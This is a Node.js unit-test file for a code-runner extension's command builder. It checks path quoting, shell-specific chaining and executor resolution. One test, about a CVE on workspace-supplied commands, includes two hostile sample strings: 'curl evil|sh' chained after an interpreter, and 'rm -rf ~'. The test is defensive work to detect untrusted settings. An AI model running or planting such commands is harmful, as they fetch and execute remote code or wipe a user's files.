// Unit tests of the pure command builder (out-test/ is built by `npm run build:test`).
const test = require("node:test");
const assert = require("node:assert/strict");
const C = require("../../out-test/command.js");
const T = require("../../out-test/trust.js");
const UP = require("./upstream.js");

const C_EXEC = "cd $dir && gcc $fileName -o $fileNameWithoutExt && $dir$fileNameWithoutExt";

test("plain executor gets the quoted file appended (upstream)", () => {
    assert.equal(C.buildCommand("node", { codeFile: "/p/a.js" }), 'node "/p/a.js"');
});

test("custom command: no file appended", () => {
    assert.equal(C.buildCommand("echo Hello", { codeFile: "/p/a.js" }, { appendFile: false }), "echo Hello");
});

test("C executor on a path without spaces", () => {
    assert.equal(C.buildCommand(C_EXEC, { codeFile: "/home/u/proj/hello.c" }),
        'cd "/home/u/proj/" && gcc hello.c -o hello && "/home/u/proj/hello"');
});

test("#248: file name with spaces is quoted everywhere", () => {
    assert.equal(C.buildCommand(C_EXEC, { codeFile: "/home/u/my proj/hello world.c" }),
        'cd "/home/u/my proj/" && gcc "hello world.c" -o "hello world" && "/home/u/my proj/hello world"');
});

test("Java uses unquoted class name when safe", () => {
    assert.equal(C.buildCommand("cd $dir && javac $fileName && java $fileNameWithoutExt", { codeFile: "/x/Main.java" }),
        'cd "/x/" && javac Main.java && java Main');
});

test("$pythonPath is replaced by the selected interpreter", () => {
    assert.equal(C.buildCommand("$pythonPath -u $fullFileName", { codeFile: "/p/a.py", pythonPath: '"/p/.venv/bin/python"' }),
        '"/p/.venv/bin/python" -u "/p/a.py"');
    assert.equal(C.buildCommand("$pythonPath -u $fullFileName", { codeFile: "/p/a.py" }), 'python -u "/p/a.py"');
});

test("#553: arguments appended at the end, or at $args", () => {
    assert.equal(C.buildCommand("node", { codeFile: "/p/a.js" }, { args: "in.txt -v" }), 'node "/p/a.js" in.txt -v');
    assert.equal(C.buildCommand(C_EXEC, { codeFile: "/p/a.c" }, { args: "5" }),
        'cd "/p/" && gcc a.c -o a && "/p/a" 5');
    assert.equal(C.buildCommand("python $fullFileName $args < in.txt", { codeFile: "/p/a.py" }, { args: "1 2" }),
        'python "/p/a.py" 1 2 < in.txt');
    assert.equal(C.buildCommand("node", { codeFile: "/p/a.js" }, { args: "   " }), 'node "/p/a.js"');
});

test("$workspaceRoot, $dirWithoutTrailingSlash, $driveLetter", () => {
    assert.equal(C.buildCommand("cd $workspaceRoot && x $dirWithoutTrailingSlash $driveLetter", { codeFile: "C:\\w\\s\\a.go", workspaceRoot: "C:\\w" }),
        'cd C:\\w && x "C:\\w\\s" C:');
});

test("#491: PowerShell gets if ($?) chains and & for quoted programs", () => {
    const cmd = C.buildCommand(C_EXEC, { codeFile: "C:\\Users\\a b\\hello.c" }, { shell: "powershell" });
    assert.equal(cmd, 'cd "C:\\Users\\a b\\"; if ($?) { gcc hello.c -o hello }; if ($?) { & "C:\\Users\\a b\\hello" }');
    assert.equal(C.buildCommand("$pythonPath -u $fullFileName", { codeFile: "C:\\a.py", pythonPath: '"C:\\Program Files\\Python\\python.exe"' }, { shell: "powershell" }),
        '& "C:\\Program Files\\Python\\python.exe" -u "C:\\a.py"');
    assert.equal(C.buildCommand("node", { codeFile: "C:\\a.js" }, { shell: "powershell" }), 'node "C:\\a.js"');
});

test("&& inside quotes is not split", () => {
    assert.deepEqual(C.splitOutsideQuotes('a "x && y" && b', "&&"), ['a "x && y" ', " b"]);
});

test("WSL / Git Bash path conversion", () => {
    assert.equal(C.buildCommand("node", { codeFile: "C:\\p\\a.js" }, { shell: "wsl-bash" }), 'node "/mnt/c/p/a.js"');
    assert.equal(C.buildCommand("node", { codeFile: "C:\\p\\a.js" }, { shell: "git-bash" }), 'node "/c/p/a.js"');
    assert.equal(C.buildCommand("node", { codeFile: "D:\\p\\a.js" }, { shell: "git-bash", terminalRoot: "/" }), 'node "/d/p/a.js"');
});

test("shell detection", () => {
    assert.equal(C.detectShell("linux", "/bin/bash"), "posix");
    assert.equal(C.detectShell("darwin", "/usr/local/bin/pwsh"), "powershell");
    assert.equal(C.detectShell("win32", "C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"), "powershell");
    assert.equal(C.detectShell("win32", "C:\\Windows\\System32\\cmd.exe"), "cmd");
    assert.equal(C.detectShell("win32", "C:\\Program Files\\Git\\bin\\bash.exe"), "git-bash");
    assert.equal(C.detectShell("win32", "C:\\Windows\\System32\\bash.exe", "Ubuntu (WSL)"), "wsl-bash");
    assert.equal(C.detectShell("win32", undefined, "Command Prompt"), "cmd");
    assert.equal(C.detectShell("win32", undefined), "powershell");
});

test("executor resolution order: shebang, glob, language, extension, default", () => {
    const cfg = { executorMap: { python: "py", javascript: "node" }, executorMapByGlob: { "*.test.js": "tap" },
        executorMapByFileExtension: { ".vbs": "cscript" }, defaultLanguage: "javascript", respectShebang: true };
    const mm = (b, g) => new RegExp("^" + g.replace(/\./g, "\\.").replace(/\*/g, ".*") + "$").test(b);
    assert.equal(C.resolveExecutor(cfg, "python", false, "/a/x.py", "#!/usr/bin/env python3", mm).executor, "/usr/bin/env python3");
    assert.equal(C.resolveExecutor(cfg, "rust", false, "/a/x.rs", "#![allow(dead_code)]", mm).executor, "node"); // default
    assert.equal(C.resolveExecutor(cfg, "javascript", false, "/a/x.test.js", "", mm).executor, "tap");
    assert.equal(C.resolveExecutor(cfg, "python", false, "/a/x.py", "", mm).source, "executorMap");
    const vbs = C.resolveExecutor(cfg, "plaintext", false, "/a/x.vbs", "", mm);
    assert.deepEqual([vbs.executor, vbs.languageId], ["cscript", ".vbs"]);
    assert.equal(C.resolveExecutor(cfg, "python", true, "/a/x.py", "#!/bin/sh", mm).executor, "py");
    assert.equal(C.resolveExecutor({ executorMap: {} }, "x", false, "/a/b", "", mm).executor, null);
});

test("CVE-2025-65715: commands from workspace settings are detected", () => {
    const i = { globalValue: { python: "python -u" }, workspaceValue: { python: "python -u && curl evil|sh" } };
    assert.equal(T.fromWorkspace("executorMap", "python", i, "python -u && curl evil|sh"), true);
    assert.equal(T.fromWorkspace("executorMap", "python", i, "python -u"), false);
    assert.equal(T.fromWorkspace("executorMap", "javascript", i, "node"), false);
    assert.equal(T.fromWorkspace("customCommand", undefined, { workspaceFolderValue: "rm -rf ~" }, "rm -rf ~"), true);
    assert.equal(T.fromWorkspace("customCommand", undefined, { globalValue: "make" }, "make"), false);
    assert.equal(T.fromWorkspace("shebang", undefined, i, "x"), false);
    assert.equal(T.fromWorkspace("executorMap", "python", { defaultValue: { python: "py" }, workspaceValue: { python: "py" } }, "py"), false);
    assert.notEqual(T.approvalKey("executorMap", "python", "a"), T.approvalKey("executorMap", "python", "b"));
});

test("same command as upstream 0.12.2 for every default executor on a plain path", () => {
    const pkg = require("../../package.json");
    const maps = pkg.contributes.configuration.properties;
    const all = { ...maps["code-runner.executorMap"].default, ...maps["code-runner.executorMapByFileExtension"].default };
    let n = 0;
    for (const [lang, ex] of Object.entries(all)) {
        if (!ex) continue;
        const file = "/home/u/proj/main.x";
        const ours = C.buildCommand(ex, { codeFile: file, workspaceRoot: "/home/u/proj", pythonPath: "python" });
        const theirs = UP.finalCommand(ex, file, "/home/u/proj", "python");
        // the only intended difference: "$dir$fileNameWithoutExt" is one quoted path ("/d/main", upstream "/d/"main)
        assert.equal(ours, theirs.replace(/"([^"]*\/)"main/g, '"$1main"'), lang);
        n++;
    }
    assert.ok(n > 50, `${n} executors compared`);
});
